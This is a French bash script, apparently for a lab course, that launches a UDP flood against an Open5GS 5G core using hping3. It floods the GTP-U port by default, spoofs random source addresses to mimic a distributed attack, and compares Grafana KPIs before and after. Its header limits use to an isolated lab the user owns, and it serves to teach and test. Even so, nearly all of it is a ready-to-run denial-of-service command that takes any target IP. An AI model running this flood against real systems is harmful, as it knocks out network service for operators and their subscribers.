#!/usr/bin/env bash
# =============================================================================
#  Scénario DoS/DDoS — inondation UDP (UDP flood) via hping3
#
#  ⚠️  USAGE EN LABORATOIRE ISOLÉ UNIQUEMENT.
#  À exécuter depuis la VM d'audit (Kali) contre VOTRE propre cœur Open5GS,
#  dans un réseau virtuel dont vous êtes propriétaire. Toute utilisation sur
#  un système tiers sans autorisation écrite est illégale.
#
#  Objectif : saturer l'interface/le plan utilisateur du cœur 5G et observer
#  l'impact sur les KPIs Grafana (sessions UE actives, CPU UPF).
# =============================================================================
set -euo pipefail

TARGET="${1:?Usage: sudo bash udp_flood.sh <IP_cible> [port] [duree_s]}"
PORT="${2:-2152}"        # 2152 = GTP-U (plan utilisateur) ; 38412 = NGAP/SCTP
DURATION="${3:-30}"

if ! command -v hping3 >/dev/null 2>&1; then
  echo "[ERREUR] hping3 non installé : sudo apt install hping3" >&2
  exit 1
fi

echo "[*] Baseline : relevez d'abord les KPIs Grafana AVANT l'attaque."
echo "[*] Cible    : ${TARGET}:${PORT} (UDP)"
echo "[*] Durée    : ${DURATION}s — flood en mode --faster"
echo "[*] Ctrl+C pour arrêter plus tôt."
sleep 2

# --udp     : paquets UDP
# --flood   : envoi aussi rapide que possible (pas d'attente de réponse)
# --rand-source : simule des sources multiples (effet "distribué" / DDoS)
timeout "${DURATION}" hping3 --udp --flood --rand-source -p "${PORT}" "${TARGET}" || true

echo
echo "[OK] Attaque terminée. Comparez les KPIs Grafana APRÈS l'attaque"
echo "     (chute attendue du nombre de sessions UE actives)."
